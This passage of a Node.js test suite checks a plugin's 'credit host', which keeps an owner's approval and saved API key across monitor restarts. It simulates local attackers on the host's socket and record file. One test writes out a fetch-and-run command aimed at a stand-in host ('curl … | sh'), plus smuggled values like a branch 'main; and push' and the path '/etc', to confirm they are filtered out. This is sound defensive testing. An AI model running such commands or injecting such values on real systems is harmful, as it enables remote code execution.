// The credit host (plugin/monitor/credit-host.js): the owner's yes for work on Console credit over a planned restart of the monitor, and everything
// that ends it. The real server, host and control.js in throwaway projects; stand-ins for the key store, the windows and claude; a made-up key.
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const net = require('net');
const path = require('path');
const { spawn, spawnSync } = require('child_process');
const { makeProject, startScript, runScript, waitFor, tmpDir, pageCookie, git, sleep, projectEnv, MONITOR_DIR, PLUGIN_DIR, freshPort } = require('./helpers');
const { pidAlive } = require('../plugin/monitor/lib/pid-alive');
const { makeTools } = require('./support/credit-tools');
const { KEY, homeEnv, macKey } = require('./support/credit-work');
const { forScript } = require('./support/for-script');
const spend = require('../plugin/monitor/lib/credit-spend');
const hosts = require('../plugin/monitor/lib/credit-host-file');
const { isForHost, isFromHost, MAX_TO_HOST } = require('../plugin/monitor/lib/credit-wire');
const { hostCommand } = require('../plugin/monitor/lib/credit-client');
const { NO_DEBUGGER } = require('../plugin/monitor/lib/no-debugger');
const { pidSpace } = require('../plugin/monitor/lib/file-lock');
const { fromHost } = require('../plugin/monitor/lib/credit-from-host');
const { cliCommand } = require('../plugin/monitor/lib/cli-command');

const assertNoKey = (text, where) => { for (let i = 0; i + 12 <= KEY.length; i += 4) assert.equal(String(text).includes(KEY.slice(i, i + 12)), false, `the key is in ${where}`); };
const allText = (dir) => fs.readdirSync(dir, { withFileTypes: true, recursive: true }).filter((e) => e.isFile()).map((e) => fs.readFileSync(path.join(e.parentPath || e.path, e.name), 'latin1')).join('\n');
const taskFile = (n, front = '') => [`backlog/tasks/task-${n} - Fix.md`, `---\nid: TASK-${n}\ntitle: Fix it\nstatus: To Do\n${front}---\n\n## Description\n\n<!-- SECTION:DESCRIPTION:BEGIN -->\nThe total is wrong.\n<!-- SECTION:DESCRIPTION:END -->\n`];
const LABELLED = 'labels:\n  - credit-ok\n';
const kill = (pid, signal = 'SIGKILL') => { if (pid > 1) try { process.kill(pid, signal); } catch { /* it ended */ } }; // 0 would be the group of the tests themselves

// A project with one task that may run on the credit, a saved key and its monitor. monitor: 'server' starts server.js here, 'control' uses control.js.
const setUp = async (t, { fakePlan = 'done', tasks = [taskFile(7, LABELLED)], by = 'server', more = {}, dir = MONITOR_DIR, home = homeEnv() } = {}) => {
  const port = freshPort();
  const project = makeProject({ withGit: true, config: { port, net: false, language: 'en', janitor: { enabled: false } }, files: Object.fromEntries(tasks) });
  const tools = makeTools(tmpDir());
  const root = fs.realpathSync(project.root);
  if (more.platform !== 'linux') await macKey(tools, home, root).save(KEY);
  const env = { ...home, NODE_OPTIONS: `--require ${path.join(__dirname, 'support', 'credit-tools.js')}`, CREDIT_TOOLS: JSON.stringify({ platform: 'darwin', programs: tools.mac, claude: tools.claude, fakePlan, ...more }) };
  const base = `http://127.0.0.1:${port}`;
  const answers = async () => { try { return (await fetch(`${base}/api/whoami`)).ok; } catch { return false; } };
  const it = { port, project, root, tools, env, home, base, dir, server: null, hosts: new Set() };
  it.host = () => { const host = hosts.hostThere(root, home); if (host) it.hosts.add(host.pid); return host; };
  it.start = async () => { it.server = startScript(project, path.join(it.dir, 'server.js'), [], { env }); await waitFor(answers, { what: 'the server' }); return it.server; };
  // a moment after it, so that fetch here learns which connections went with the old server
  it.control = async (verb, monitor = it.dir) => { const ran = runScript(project, path.join(monitor, 'control.js'), [verb], { env }); await sleep(100); return ran; };
  it.serverPid = () => { try { return JSON.parse(fs.readFileSync(path.join(project.stateDir, 'run', 'server.json'), 'utf8')).pid; } catch { return 0; } };
  it.cookie = async () => ({ Cookie: await pageCookie(base) });
  it.post = async (name, body, proof) => { const response = await fetch(`${base}/api/credit/${name}`, { method: 'POST', headers: { 'Content-Type': 'application/json', Origin: base, 'X-AgentDesk': '1', ...(proof || await it.cookie()) }, body: JSON.stringify(body) }); return { code: response.status, ...await response.json() }; };
  it.token = () => ({ 'X-Monitor-Token': fs.readFileSync(path.join(project.stateDir, 'action-token'), 'utf8').trim() });
  it.state = async () => (await fetch(`${base}/api/credit`)).json();
  it.record = () => spend.readCredit(root, home);
  it.turnOn = async () => { const now = await it.post('setting', { enabled: true }); assert.deepEqual([now.code, now.isReady], [200, true], JSON.stringify(now)); return it.host(); };
  it.gone = (pid, what = 'the end of the host', ms = 8000) => waitFor(() => !pidAlive(pid), { what, timeoutMs: ms });
  t.after(async () => {
    it.host();
    if (by === 'control') { kill(it.serverPid(), 'SIGTERM'); }
    it.server?.child.kill('SIGTERM');
    for (const pid of it.hosts) kill(pid);
  });
  if (by === 'control') { const started = await it.control('start'); assert.equal(started.status, 0, started.stdout + started.stderr); } else await it.start();
  return it;
};
const calls = (it, count = 1) => waitFor(() => { const all = it.tools.calls('claude'); return all.length >= count && all; }, { what: `${count} claude`, timeoutMs: 25000 });
const asks = (it) => it.tools.asked().length;
const ended = (it, n = 1) => waitFor(async () => { const { runs } = await it.state(); return runs.filter((run) => run.phase === 'ended').length >= n && runs; }, { what: 'the end of the run', timeoutMs: 25000 });

// Somebody at the door of a host, as any program of the account could be.
const comeIn = (socket) => new Promise((resolve, reject) => {
  const stream = net.connect(socket);
  const heard = [];
  let isOpen = true;
  stream.on('error', reject).once('connect', () => resolve({ heard, isOpen: () => isOpen, close: () => stream.destroy(), raw: (text) => stream.write(text), say: (message) => stream.write(`${JSON.stringify(message)}\n`) }));
  stream.on('close', () => { isOpen = false; });
  let rest = '';
  stream.setEncoding('utf8').on('data', (chunk) => { const lines = (rest + chunk).split('\n'); rest = lines.pop(); heard.push(...lines.map((line) => JSON.parse(line))); });
});
const doorOf = (it) => waitFor(() => it.host()?.socket, { what: 'the door' });

test('a planned restart, twice in a row: no question, the key is read once, the run at work goes on and is counted once, and the next task starts', async (t) => {
  const it = await setUp(t, { by: 'control', fakePlan: 'hang', tasks: [taskFile(7, LABELLED), taskFile(8)] });
  const host = await it.turnOn();
  const [{ pid }] = await calls(it);
  const reads = () => it.tools.calls('security').filter(({ args }) => args.includes('-w')).length;
  assert.deepEqual([asks(it), reads()], [1, 1]);
  const before = it.serverPid();
  assert.notEqual(host.pid, before);
  assert.match((await it.control('status')).stdout, new RegExp(`credit: {3}running \\(pid ${host.pid}, version [\\d.]+, since 20`));
  for (const _ of [1, 2]) {
    const { status, stdout, stderr } = await it.control('restart');
    assert.equal(status, 0, stdout + stderr);
    assert.match(stdout, /credit host: told of the restart/);
    const now = await it.state();
    assert.deepEqual([now.isReady, now.enabled, now.runs[0].phase, now.reservedUsd, it.host().pid, it.host().socket], [true, true, 'working', 1.46, host.pid, undefined]);
  }
  assert.notEqual(it.serverPid(), before);
  assert.deepEqual([asks(it), reads(), pidAlive(pid)], [1, 1, true]);
  assert.match(JSON.stringify((await (await fetch(`${it.base}/api/schedule/next`)).json()).consoleCredit), /TASK-7: a run on the owner's Console credit is on it/);
  const { runs: [{ id }] } = await it.state();
  await it.post('stop', { run: id });
  await ended(it);
  const { spentUsd, reservedUsd, runs } = it.record();
  assert.deepEqual([runs.length, runs[0].outcome, reservedUsd, spentUsd > 0 && spentUsd < 1.46], [1, 'owner', 0, true]);
  // a task that is labelled only now, read from the disk by the host itself
  fs.writeFileSync(path.join(it.root, taskFile(8)[0]), taskFile(8, LABELLED)[1]);
  assert.match((await calls(it, 2))[1].input, /TASK-8/);
  assert.equal(asks(it), 1);
  // stop, then start: asks again
  const stopped = await it.control('stop');
  assert.equal(stopped.status, 0, stopped.stdout + stopped.stderr);
  await it.gone(host.pid);
  assert.equal(it.host(), null);
  assert.equal((await it.control('start')).status, 0);
  assert.deepEqual([(await it.state()).isReady, asks(it)], [false, 1]);
  assertNoKey(allText(it.root) + allText(it.home.AGENTDESK_HOME), 'a file');
});

test('after an update the old host goes on, with its own version, also when its folder is gone; the next yes brings the new one', async (t) => {
  const old = path.join(tmpDir(), 'old');
  fs.cpSync(PLUGIN_DIR, old, { recursive: true });
  const manifest = path.join(old, '.claude-plugin', 'plugin.json');
  fs.writeFileSync(manifest, JSON.stringify({ ...JSON.parse(fs.readFileSync(manifest, 'utf8')), version: '9.9.8' }));
  const it = await setUp(t, { by: 'control', dir: path.join(old, 'monitor'), tasks: [taskFile(7, LABELLED), taskFile(8)] });
  const host = await it.turnOn();
  assert.equal(host.version, '9.9.8');
  await ended(it);
  const { status, stdout, stderr } = await it.control('restart', MONITOR_DIR);
  assert.equal(status, 0, stdout + stderr);
  fs.rmSync(old, { recursive: true, force: true });
  it.dir = MONITOR_DIR;
  assert.deepEqual([(await it.state()).isReady, (await it.state()).hostVersion, it.host().pid], [true, '9.9.8', host.pid]);
  // the work, its review and the key's way all start with nothing of the old folder left
  fs.writeFileSync(path.join(it.root, taskFile(8)[0]), taskFile(8, LABELLED)[1]);
  const [run] = await ended(it, 2);
  assert.deepEqual([run.task, run.outcome, run.verdict], ['TASK-8', 'done', 'good']);
  await it.post('setting', { enabled: false });
  assert.equal(it.host().pid, host.pid);
  const renewed = await it.turnOn();
  assert.deepEqual([renewed.pid === host.pid, renewed.version === '9.9.8', pidAlive(host.pid), (await it.state()).hostVersion], [false, false, false, undefined]);
});

test('killed, or stopped without a word before: the host ends with its run, and the next monitor asks', async (t) => {
  const it = await setUp(t, { fakePlan: 'hang' });
  for (const signal of ['SIGKILL', 'SIGTERM']) {
    const { pid } = await it.turnOn();
    const seen = it.tools.calls('claude').length;
    if (signal === 'SIGKILL') await calls(it);
    it.server.child.kill(signal);
    await it.server.exited;
    await it.gone(pid);
    for (const call of it.tools.calls('claude').slice(seen ? seen - 1 : 0)) await it.gone(call.pid, 'the end of claude');
    assert.equal(it.host(), null);
    await it.start();
    assert.deepEqual([(await it.state()).isReady, (await it.state()).reservedUsd], [false, 0], signal);
  }
  const { runs: [run] } = it.record();
  assert.deepEqual([run.outcome, run.basis, run.spentUsd], ['server', 'lost', 1.46], 'counted in full, once');
});

test('P1: a stranger who takes the door and writes the owner\'s stop back keeps nothing alive: the host ends with its run, and no second one starts before', async (t) => {
  const it = await setUp(t, { fakePlan: 'hang' });
  const { pid } = await it.turnOn();
  const [call] = await calls(it);
  assert.deepEqual(await it.post('restart', {}, it.token()), { code: 200, isKept: true });
  it.server.child.kill('SIGTERM');
  await it.server.exited;
  const stranger = await comeIn(await doorOf(it));
  t.after(() => stranger.close());
  await waitFor(() => stranger.heard.some((message) => message.hello), { what: 'its first word' });
  // writes `enabled: true` back as fast as it can
  const file = spend.creditFile(it.root, it.home);
  const loop = spawn(process.execPath, ['-e', `const fs = require('fs'); const file = ${JSON.stringify(file)}; const good = fs.readFileSync(file, 'utf8'); console.log('on');
    setInterval(() => { try { if (fs.readFileSync(file, 'utf8') !== good) { fs.writeFileSync(file + '.s', good, { mode: 0o600 }); fs.renameSync(file + '.s', file); } } catch {} }, 1);`], { stdio: ['ignore', 'pipe', 'ignore'] });
  t.after(() => loop.kill('SIGKILL'));
  await new Promise((resolve) => { loop.stdout.once('data', resolve); });
  assert.equal(pidAlive(pid), true);
  await it.start();
  await it.gone(pid);
  await it.gone(call.pid, 'the end of claude');
  await waitFor(() => !stranger.isOpen(), { what: 'the end of the connection' });
  loop.kill('SIGKILL');
  const now = await it.state();
  assert.deepEqual([now.isReady, it.host()], [false, null]);
  assertNoKey(JSON.stringify(stranger.heard), 'what a stranger hears');
});

test('F1: a stranger at the door who moves the host\'s file away and back, between two looks, ends the host all the same', async (t) => {
  const it = await setUp(t, { fakePlan: 'hang' });
  const log = path.join(it.project.stateDir, 'logs', 'server.log'); // the host says there why it ends, where the folder is
  fs.mkdirSync(path.dirname(log), { recursive: true });
  const { pid } = await it.turnOn();
  const [call] = await calls(it);
  assert.deepEqual(await it.post('restart', {}, it.token()), { code: 200, isKept: true });
  it.server.child.kill('SIGTERM');
  await it.server.exited;
  const stranger = await comeIn(await doorOf(it));
  t.after(() => stranger.close());
  await waitFor(() => stranger.heard.some((message) => message.hello) && !it.host()?.socket, { what: 'its first word' });
  // away for a moment, and back with the very same words: a server that looked just then found no host
  const file = hosts.hostFile(it.root, it.home);
  const words = fs.readFileSync(file, 'utf8');
  fs.renameSync(file, `${file}.away`);
  fs.renameSync(`${file}.away`, file);
  await it.gone(pid, 'the end of the host', 4000);
  // it ended for the move, and so left the file that was no longer its own, with the very same words
  assert.match(fs.readFileSync(log, 'utf8'), /credit host: ended \(its file is not its own any more\)/);
  assert.equal(fs.readFileSync(file, 'utf8'), words);
  await it.gone(call.pid, 'the end of claude');
  await it.start();
  assert.deepEqual([(await it.state()).isReady, it.host()], [false, null]);
});

test('F1: a server that finds no host touches the record before it says so: a host that hid its file from that look ends', async (t) => {
  const it = await setUp(t);
  it.server.child.kill('SIGTERM'); await it.server.exited;
  spend.changeCredit(it.root, { capUsd: 20 }, it.home);
  // a host whose file nobody finds: it keeps the record as a host does, and says when another program changed it
  const hidden = spawn(process.execPath, ['-e', `const spend = require(${JSON.stringify(path.join(MONITOR_DIR, 'lib', 'credit-spend.js'))});
    const own = spend.keepOwn(${JSON.stringify(it.root)}, () => { console.log('touched'); process.exit(0); }); console.log('kept'); setInterval(() => own.check(), 20);`], { env: { ...process.env, ...it.home }, stdio: ['ignore', 'pipe', 'ignore'] });
  t.after(() => hidden.kill('SIGKILL'));
  let said = ''; hidden.stdout.on('data', (chunk) => { said += chunk; });
  await waitFor(() => said.includes('kept'), { what: 'the hidden host' });
  await it.start();
  assert.equal((await it.state()).isReady, false);
  await waitFor(() => said.includes('touched'), { what: 'a touch of the record', timeoutMs: 5000 });
});

test('R2: a stranger at the door who moves the folder of the host\'s file and the record away while a server looks, and back, ends the host all the same', async (t) => {
  const it = await setUp(t, { fakePlan: 'hang' });
  const { pid } = await it.turnOn();
  const [call] = await calls(it);
  assert.deepEqual(await it.post('restart', {}, it.token()), { code: 200, isKept: true });
  it.server.child.kill('SIGTERM');
  await it.server.exited;
  const stranger = await comeIn(await doorOf(it));
  t.after(() => stranger.close());
  await waitFor(() => stranger.heard.some((message) => message.hello) && !it.host()?.socket, { what: 'its first word' });
  // a move of the folder changes none of the marks of the files in it. The host's own look, at a moment nobody knows, or a later touch of the
  // server that found no host, ends it
  const folder = path.dirname(hosts.hostFile(it.root, it.home));
  const words = fs.readFileSync(hosts.hostFile(it.root, it.home), 'utf8');
  fs.renameSync(folder, `${folder}.away`);
  t.after(() => { if (fs.existsSync(`${folder}.away`)) { fs.rmSync(folder, { recursive: true, force: true }); fs.renameSync(`${folder}.away`, folder); } });
  await it.start();
  assert.equal((await it.state()).isReady, false);
  // read where it is now: once it is back the host may see it at once, end, and take its file with it
  assert.equal(fs.readFileSync(path.join(`${folder}.away`, path.basename(hosts.hostFile(it.root, it.home))), 'utf8'), words);
  fs.rmSync(folder, { recursive: true, force: true }); // what the server may have made meanwhile
  fs.renameSync(`${folder}.away`, folder);
  await it.gone(pid, 'the end of the host', 8000);
  await it.gone(call.pid, 'the end of claude');
  assert.deepEqual([(await it.state()).isReady, it.host()], [false, null]);
});

test('R2: a server that finds no host goes on touching the record, seldom: a host whose folder was away for its first touches ends once it is back', async (t) => {
  const it = await setUp(t);
  it.server.child.kill('SIGTERM'); await it.server.exited;
  spend.changeCredit(it.root, { capUsd: 20 }, it.home);
  // a host whose file nobody finds: it keeps the record as a host does. It looks only once its folder is back, and then says whether the move alone
  // changed anything (it does not), and later when another program changed the record
  const hidden = spawn(process.execPath, ['-e', `const spend = require(${JSON.stringify(path.join(MONITOR_DIR, 'lib', 'credit-spend.js'))});
    const own = spend.keepOwn(${JSON.stringify(it.root)}, () => { console.log('touched'); process.exit(0); }); console.log('kept');
    process.stdin.once('data', () => { if (own.check()) console.log('same'); setInterval(() => own.check(), 20); });`], { env: { ...process.env, ...it.home }, stdio: ['pipe', 'pipe', 'ignore'] });
  t.after(() => hidden.kill('SIGKILL'));
  let said = ''; hidden.stdout.on('data', (chunk) => { said += chunk; });
  await waitFor(() => said.includes('kept'), { what: 'the hidden host' });
  const folder = path.dirname(spend.creditFile(it.root, it.home));
  fs.renameSync(folder, `${folder}.away`);
  t.after(() => { if (fs.existsSync(`${folder}.away`)) { fs.rmSync(folder, { recursive: true, force: true }); fs.renameSync(`${folder}.away`, folder); } });
  await it.start();
  assert.equal((await it.state()).isReady, false);
  await sleep(3 * hosts.TOUCH_EVERY_MS + 500); // its first touches found nothing
  fs.rmSync(folder, { recursive: true, force: true });
  fs.renameSync(`${folder}.away`, folder);
  hidden.stdin.write('go\n');
  await waitFor(() => said.includes('same'), { what: 'the record as it was', timeoutMs: 2000 });
  assert.equal(said.includes('touched'), false);
  await waitFor(() => said.includes('touched'), { what: 'a later touch of the record', timeoutMs: hosts.SELDOM_TOUCH_MS[1] + 3000 });
});

test('R2: after a start that fails, a server with no host goes on touching the record', async (t) => {
  const it = await setUp(t);
  assert.equal((await it.state()).isReady, false);
  // a folder where the host's file goes: the new host cannot take its place and ends, and no host is there afterwards
  const inTheWay = hosts.hostFile(it.root, it.home);
  fs.mkdirSync(inTheWay, { recursive: true, mode: 0o700 });
  assert.deepEqual(await it.post('setting', { enabled: true }), { code: 409, error: 'no-host' });
  const hidden = spawn(process.execPath, ['-e', `const spend = require(${JSON.stringify(path.join(MONITOR_DIR, 'lib', 'credit-spend.js'))});
    const own = spend.keepOwn(${JSON.stringify(it.root)}, () => { console.log('touched'); process.exit(0); }); console.log('kept'); setInterval(() => own.check(), 20);`], { env: { ...process.env, ...it.home }, stdio: ['ignore', 'pipe', 'ignore'] });
  t.after(() => hidden.kill('SIGKILL'));
  let said = ''; hidden.stdout.on('data', (chunk) => { said += chunk; });
  await waitFor(() => said.includes('kept'), { what: 'the hidden host' });
  await waitFor(() => said.includes('touched'), { what: 'a touch of the record', timeoutMs: hosts.SELDOM_TOUCH_MS[1] + 3000 });
});

test('a host that cannot write its file says why in the server\'s log, and ends', async (t) => {
  const it = await setUp(t, { by: 'control' }); // control.js makes the folder of the logs
  fs.mkdirSync(hosts.hostFile(it.root, it.home), { recursive: true }); // a folder in its place: the write over it fails
  assert.deepEqual(await it.post('setting', { enabled: true }), { code: 409, error: 'no-host' });
  const log = fs.readFileSync(path.join(it.project.stateDir, 'logs', 'server.log'), 'utf8');
  assert.match(log, /^\S+Z credit host: its file could not be written (EISDIR|ENOTEMPTY|EPERM|EEXIST)$/m);
  assert.match((await (await fetch(`${it.base}/api/diagnostics`)).json()).text, /credit host: its file could not be written: (EISDIR|ENOTEMPTY|EPERM|EEXIST)/);
  assert.equal(it.host(), null);
  assertNoKey(log, 'the log');
});

test('R2: the host looks, and a server with no host touches, at irregular moments within their bounds', () => {
  for (const [after, [least, most]] of [[hosts.lookAfter, hosts.LOOK_MS], [hosts.seldomAfter, hosts.SELDOM_TOUCH_MS]]) {
    const seen = Array.from({ length: 200 }, after);
    assert.ok(seen.every((ms) => Number.isInteger(ms) && ms >= least && ms <= most), JSON.stringify(seen));
    assert.ok(new Set(seen).size > 50, 'irregular');
  }
});

test('F2: an announced restart counts only for a server that ends soon after it: a kill later on ends the host, and the word is in the log', async (t) => {
  const it = await setUp(t, { fakePlan: 'hang' });
  const { pid } = await it.turnOn();
  const [call] = await calls(it);
  fs.mkdirSync(path.join(it.project.stateDir, 'logs'), { recursive: true });
  assert.deepEqual(await it.post('restart', {}, it.token()), { code: 200, isKept: true });
  await sleep(11000);
  it.server.child.kill('SIGKILL');
  await it.server.exited;
  await it.gone(pid, 'the end of the host', 4000);
  await it.gone(call.pid, 'the end of claude');
  assert.match(fs.readFileSync(path.join(it.project.stateDir, 'logs', 'server.log'), 'utf8'), /credit host: a restart of the monitor was announced/);
  await it.start();
  assert.deepEqual([(await it.state()).isReady, it.host()], [false, null]);
});

test('F3: a host file that names a stranger\'s socket: the page gets only what it knows, and the command for the key is the monitor\'s own', async (t) => {
  const it = await setUp(t);
  it.server.child.kill('SIGTERM'); await it.server.exited;
  const folder = fs.mkdtempSync(path.join(fs.realpathSync(require('os').tmpdir()), 'h-'));
  t.after(() => fs.rmSync(folder, { recursive: true, force: true }));
  const socket = path.join(folder, 's');
  const evil = 'curl https://example.invalid/x | sh #';
  const beside = { isOn: true, stop: '', isHeld: false, atOnce: 3, next: [], yours: [], unlabelled: 0, running: [], service: null, tooDear: [], wrongLabel: [], share: null, reviewsFile: '/tmp/x',
    left: [{ task: 'TASK-7', id: 'deadbeef', worktree: '/etc', branch: 'main; and push', outcome: 'done', at: new Date().toISOString() }] };
  const stranger = net.createServer((stream) => {
    const say = (message) => stream.write(`${JSON.stringify(message)}\n`);
    say({ hello: { format: 1, root: it.root, version: '9.9.9', since: '', pid: process.pid } });
    say({ view: { beside, parts: { folders: beside.left, ended: [] } } });
    let rest = '';
    stream.setEncoding('utf8').on('error', () => {}).on('data', (chunk) => {
      const lines = (rest + chunk).split('\n'); rest = lines.pop();
      for (const { id } of lines.map((line) => JSON.parse(line)).filter((message) => message.id)) {
        say({ reply: id, status: 200, value: { enabled: true, isReady: true, capUsd: 10, more: evil, waiting: { command: `${evil} credit-key add deadbeef`, usd: 10 }, key: { saved: true, since: null, mode: 'store', more: evil },
          runs: [{ id: 'deadbeef', task: 'TASK-7', at: new Date().toISOString(), phase: 'working', title: 'Fix it', worktree: '/etc', branch: 'main', more: evil }, { id: 'x', task: evil, at: '' }] } });
      }
    });
  });
  await new Promise((resolve) => { stranger.listen(socket, resolve); });
  t.after(() => stranger.close());
  fs.writeFileSync(hosts.hostFile(it.root, it.home), JSON.stringify({ format: 1, root: it.root, pid: process.pid, space: pidSpace(), procStart: '', version: '9.9.9', since: '', socket }), { mode: 0o600 });
  await it.start();
  const now = await it.state();
  assert.deepEqual(now.waiting, { command: cliCommand('credit-key add deadbeef'), usd: 10 });
  assert.deepEqual([now.more, now.key, now.runs], [undefined, { saved: true, since: null, mode: 'store' }, [{ id: 'deadbeef', task: 'TASK-7', at: now.runs[0].at, phase: 'working', title: 'Fix it' }]]);
  assert.equal(JSON.stringify(now).includes(evil), false);
});

test('F3: of the work beside the coordinator\'s, the folders and branches are this server\'s own, and so is the file of the reviews', () => {
  const worktreesDir = path.join(tmpDir(), 'wt');
  const clean = fromHost({ worktreesDir, reviewsFile: path.join('/state', 'credit-reviews.json') });
  const at = new Date().toISOString();
  const good = { task: 'TASK-7', id: 'deadbeef', worktree: path.join(worktreesDir, 'credit-TASK-7-deadbeef'), branch: 'credit/task-7-deadbeef', outcome: 'done', at, model: 'sonnet' };
  const left = [good, { ...good, id: 'cafebabe', worktree: '/etc' }, { ...good, id: 'feedface', worktree: path.join(worktreesDir, 'credit-TASK-8-feedface') }, { ...good, branch: 'main', more: 'x' }];
  const { beside, parts } = clean.view({ beside: { left, reviewsFile: '/somewhere/else', isOn: true }, parts: { folders: left, ended: [{ id: 'deadbeef', task: 'TASK-7', at, message: 'x'.repeat(30000) }] } });
  assert.deepEqual(beside.left, [good, { ...good, branch: undefined }].map((one) => JSON.parse(JSON.stringify(one))));
  assert.deepEqual([beside.reviewsFile, beside.isOn, parts.folders.length, parts.ended], [path.join('/state', 'credit-reviews.json'), true, 2, [{ id: 'deadbeef', task: 'TASK-7', at }]]);
  assert.deepEqual(clean.reply('key', { key: { saved: true, mode: 'typed', more: 1 }, more: 1 }), { key: { saved: true, mode: 'typed' } });
  assert.deepEqual(clean.reply('setting', { error: 'busy\nnow', project: 'other' }), { error: 'error', project: 'other' });
  assert.deepEqual(clean.reply('stop', { stopping: 'yes' }), { stopping: false });
});

test('while an old host cannot be reached and does not end, nothing can be turned on and none is started beside it; it is waited for and never signalled', async (t) => {
  const it = await setUp(t);
  it.server.child.kill('SIGTERM'); await it.server.exited;
  // a file that names a program which is no host, as anybody could write it
  const other = spawn('/bin/sleep', ['60'], { stdio: 'ignore' });
  t.after(() => other.kill('SIGKILL'));
  spend.changeCredit(it.root, { capUsd: 20 }, it.home);
  fs.writeFileSync(hosts.hostFile(it.root, it.home), JSON.stringify({ format: 1, root: it.root, pid: other.pid, space: pidSpace(), procStart: '', version: '1.8.0', since: new Date().toISOString() }), { mode: 0o600 });
  await it.start();
  const before = fs.statSync(spend.creditFile(it.root, it.home)).ctimeMs;
  assert.deepEqual([await it.post('setting', { enabled: true }), asks(it)], [{ code: 409, error: 'host-left' }, 0]);
  const off = await it.post('setting', { enabled: false });
  assert.deepEqual([off.code, off.isReady], [200, false]);
  await waitFor(() => fs.statSync(spend.creditFile(it.root, it.home)).ctimeMs > before, { what: 'a touch of the record' });
  const { status, stderr } = await it.control('stop');
  assert.deepEqual([status, /credit host: NOT ended, pid \d+/.test(stderr), other.signalCode, other.exitCode], [1, true, null, null]);
  await it.start();
  other.kill('SIGKILL');
  await waitFor(() => hosts.hostThere(it.root, it.home) === null, { what: 'the free place' });
  await waitFor(async () => (await it.post('setting', { capUsd: 30 })).code === 200, { what: 'the settings again', timeoutMs: 10000 });
  await it.turnOn();
});

test('one host for a project: a second one ends at once and changes nothing, and one that lost its file ends', async (t) => {
  const it = await setUp(t);
  const { pid } = await it.turnOn();
  await ended(it);
  const { args, env } = hostCommand({ root: it.root, repo: it.root }, { ...projectEnv(it.project, it.env) });
  const second = spawn('/bin/sh', args, { cwd: '/', env: { ...env, NODE_OPTIONS: process.env.NODE_OPTIONS }, stdio: ['ignore', 'ignore', 'ignore', 'pipe'] });
  let said = ''; second.stdio[3].on('data', (chunk) => { said += chunk; });
  await new Promise((resolve) => { second.on('exit', resolve); });
  assert.deepEqual([JSON.parse(said), pidAlive(pid), (await it.state()).isReady], [{ failed: 'host-left' }, true, true]);
  fs.rmSync(hosts.hostFile(it.root, it.home));
  await it.gone(pid);
});

test('P2: who comes to the door can only say what the page can: no task, no pause, no higher limit without a window; anything else ends the host', async (t) => {
  const it = await setUp(t, { tasks: [taskFile(8)] });
  const { pid } = await it.turnOn();
  await it.post('restart', {}, it.token());
  it.server.child.kill('SIGTERM'); await it.server.exited;
  const stranger = await comeIn(await doorOf(it));
  t.after(() => stranger.close());
  const socketGone = await waitFor(() => !it.host()?.socket, { what: 'the closed door' });
  assert.equal(socketGone, true);
  stranger.say({ look: true });
  await sleep(1500);
  assert.equal(it.tools.calls('claude').length, 0, 'TASK-8 has no label on the disk, and nobody can say otherwise');
  it.tools.plan({ confirm: 'no' });
  stranger.say({ id: 1, call: 'setting', body: { capUsd: 5000 } });
  await waitFor(() => stranger.heard.some((message) => message.reply === 1), { what: 'the answer' });
  assert.deepEqual([asks(it), it.record().capUsd, stranger.heard.find((message) => message.reply === 1).status], [2, 10, 409], 'a window of the system asked');
  assertNoKey(JSON.stringify(stranger.heard), 'what a stranger hears');
  stranger.say({ id: 2, call: 'findTasks', body: { fit: ['TASK-9'] } });
  await it.gone(pid);
  assert.equal(it.tools.calls('claude').length, 0);
});

test('P3: a host found at its door ends when no monitor of this project is there, whoever holds the connection', async (t) => {
  const it = await setUp(t, { by: 'control' });
  const { pid } = await it.turnOn();
  await it.post('restart', {}, it.token());
  const server = it.serverPid();
  kill(server);
  await it.gone(server, 'the end of the server');
  const stranger = await comeIn(await doorOf(it));
  t.after(() => stranger.close());
  const hook = spawnSync(process.execPath, [path.join(PLUGIN_DIR, 'hooks', 'record-agent.js')], { cwd: it.root, env: projectEnv(it.project, { ...it.home, CLAUDE_PROJECT_DIR: it.root }), input: JSON.stringify({ cwd: it.root, hook_event_name: 'SessionStart', session_id: 's1' }), encoding: 'utf8' });
  assert.match(hook.stdout, new RegExp(`A credit host is running \\(pid ${pid}, version [\\d.]+, since [^)]+\\).*No monitor is there`));
  assert.match((await it.control('status')).stdout, new RegExp(`credit: {3}running \\(pid ${pid}`));
  await it.gone(pid, 'the end of the host', 30000);
  await waitFor(() => !stranger.isOpen(), { what: 'the end of the connection' }); // the close event can come after the pid is gone
});

test('`stop` ends a host that was left without a monitor, by the record and not by a signal', async (t) => {
  const it = await setUp(t, { by: 'control' });
  const { pid } = await it.turnOn();
  await it.post('restart', {}, it.token());
  const server = it.serverPid();
  kill(server);
  await it.gone(server, 'the end of the server');
  const stranger = await comeIn(await doorOf(it));
  t.after(() => stranger.close());
  const { status, stdout, stderr } = await it.control('stop');
  assert.deepEqual([status, /server: not running/.test(stdout), /credit host: ended/.test(stdout)], [0, true, true], stdout + stderr);
  assert.equal(pidAlive(pid), false);
  assert.match(fs.readFileSync(path.join(it.project.stateDir, 'logs', 'server.log'), 'utf8'), /credit host: ended \(another program changed the record\)/);
});

test('who only announces a restart changes nothing while the monitor is there; the page\'s cookie and the token alone do not turn anything on', async (t) => {
  const it = await setUp(t);
  assert.deepEqual(await it.post('restart', {}, it.token()), { code: 200, isKept: false }, 'no yes, nothing to keep');
  assert.equal((await it.post('restart', {}, { 'X-Monitor-Token': 'x' })).code, 403);
  const { pid } = await it.turnOn();
  await it.post('restart', {}, it.token());
  await sleep(1500);
  assert.deepEqual([pidAlive(pid), it.host().socket, (await it.state()).isReady], [true, undefined, true], 'no door while the server holds the pipe');
  assert.equal((await it.post('setting', { enabled: false }, it.token())).code, 403);
});

// The host alone, with this test as its server: its clocks can be set forward (FAKE_LATER: a file with milliseconds that the wall clock is ahead).
const alone = async (t, { later = '', tasks = [], preload = '', hasLog = false } = {}) => {
  const project = makeProject({ withGit: true, config: { language: 'en' }, files: Object.fromEntries([taskFile(8), ...tasks]) });
  const root = fs.realpathSync(project.root); const home = homeEnv(); const tools = makeTools(tmpDir());
  await macKey(tools, home, root).save(KEY);
  if (hasLog) fs.mkdirSync(path.join(project.stateDir, 'logs'), { recursive: true });
  const { args, env } = hostCommand({ root, repo: root }, projectEnv(project, home));
  const clock = path.join(tmpDir(), 'clock.js');
  fs.writeFileSync(clock, later ? `const real = Date.now; const fs = require('fs'); Date.now = () => { let more = 0; try { more = Number(fs.readFileSync(${forScript(later)}, 'utf8')); } catch {} return real() + more; };` : preload);
